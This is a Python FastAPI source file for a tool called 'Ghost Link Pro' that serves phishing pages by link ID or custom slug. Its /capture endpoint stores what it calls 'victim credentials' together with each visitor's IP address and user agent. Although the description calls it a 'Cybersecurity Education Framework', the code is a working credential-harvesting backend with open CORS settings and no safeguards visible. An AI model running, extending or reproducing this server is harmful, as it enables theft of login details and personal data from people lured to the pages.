"""
GHOST LINK PRO — Web Server (FastAPI)
Production-grade HTTP server with dynamic port binding.
"""

from fastapi import FastAPI, Request, HTTPException, BackgroundTasks
from fastapi.responses import HTMLResponse, JSONResponse
from fastapi.middleware.cors import CORSMiddleware
import logging
import json

from config import Config, TEMPLATES
from data_manager import data_manager, Link, Victim
from templates_engine import TemplateEngine

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

app = FastAPI(
    title="Ghost Link Pro",
    description="Cybersecurity Education Framework",
    version="2.0.0"
)

# CORS middleware
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

@app.get("/", response_class=HTMLResponse)
async def root():
    """Health check endpoint."""
    return "<h1>🕷️ Ghost Link Pro — Server Active</h1>"

@app.get("/link/{link_id}", response_class=HTMLResponse)
async def serve_phishing_page(link_id: str, request: Request):
    """Serve phishing template by link ID."""
    link = data_manager.get_link(link_id)
    
    if not link or not link.active:
        raise HTTPException(status_code=404, detail="Link not found")
    
    # Build capture URL
    base_url = str(request.base_url).rstrip('/')
    capture_url = f"{base_url}/capture/{link_id}"
    
    try:
        html = TemplateEngine.get_template(link.template, capture_url)
        return HTMLResponse(content=html, media_type="text/html; charset=utf-8")
    except Exception as e:
        logger.error(f"Template error: {e}")
        raise HTTPException(status_code=500, detail="Template rendering error")

@app.get("/s/{slug}", response_class=HTMLResponse)
async def serve_by_slug(slug: str, request: Request):
    """Serve phishing template by custom slug."""
    link = data_manager.get_link_by_slug(slug)
    
    if not link or not link.active:
        raise HTTPException(status_code=404, detail="Link not found")
    
    base_url = str(request.base_url).rstrip('/')
    capture_url = f"{base_url}/capture/{link.id}"
    
    try:
        html = TemplateEngine.get_template(link.template, capture_url)
        return HTMLResponse(content=html, media_type="text/html; charset=utf-8")
    except Exception as e:
        logger.error(f"Template error: {e}")
        raise HTTPException(status_code=500, detail="Template rendering error")

@app.post("/capture/{link_id}")
async def capture_data(link_id: str, request: Request, background_tasks: BackgroundTasks):
    """Capture victim credentials."""
    link = data_manager.get_link(link_id)
    
    if not link:
        raise HTTPException(status_code=404, detail="Invalid link")
    
    try:
        body = await request.body()
        victim_data = json.loads(body.decode()) if body else {}
    except json.JSONDecodeError:
        victim_data = {"raw": body.decode() if body else ""}
    
    # Extract metadata
    client_ip = request.client.host if request.client else "unknown"
    user_agent = request.headers.get("user-agent", "Unknown")
    
    # Create victim record
    victim = Victim(
        link_id=link_id,
        data=victim_data,
        ip=client_ip,
        user_agent=user_agent,
        time=__import__('datetime').datetime.now().isoformat(),
        notified=False
    )
    
    victim_idx = data_manager.add_victim(victim)
    logger.info(f"Captured victim #{victim_idx} for link {link_id}")
    
    return JSONResponse(content={"success": True, "message": "Captured"})

@app.get("/health")
async def health_check():
    """Render health check."""
    return {"status": "healthy", "version": "2.0.0"}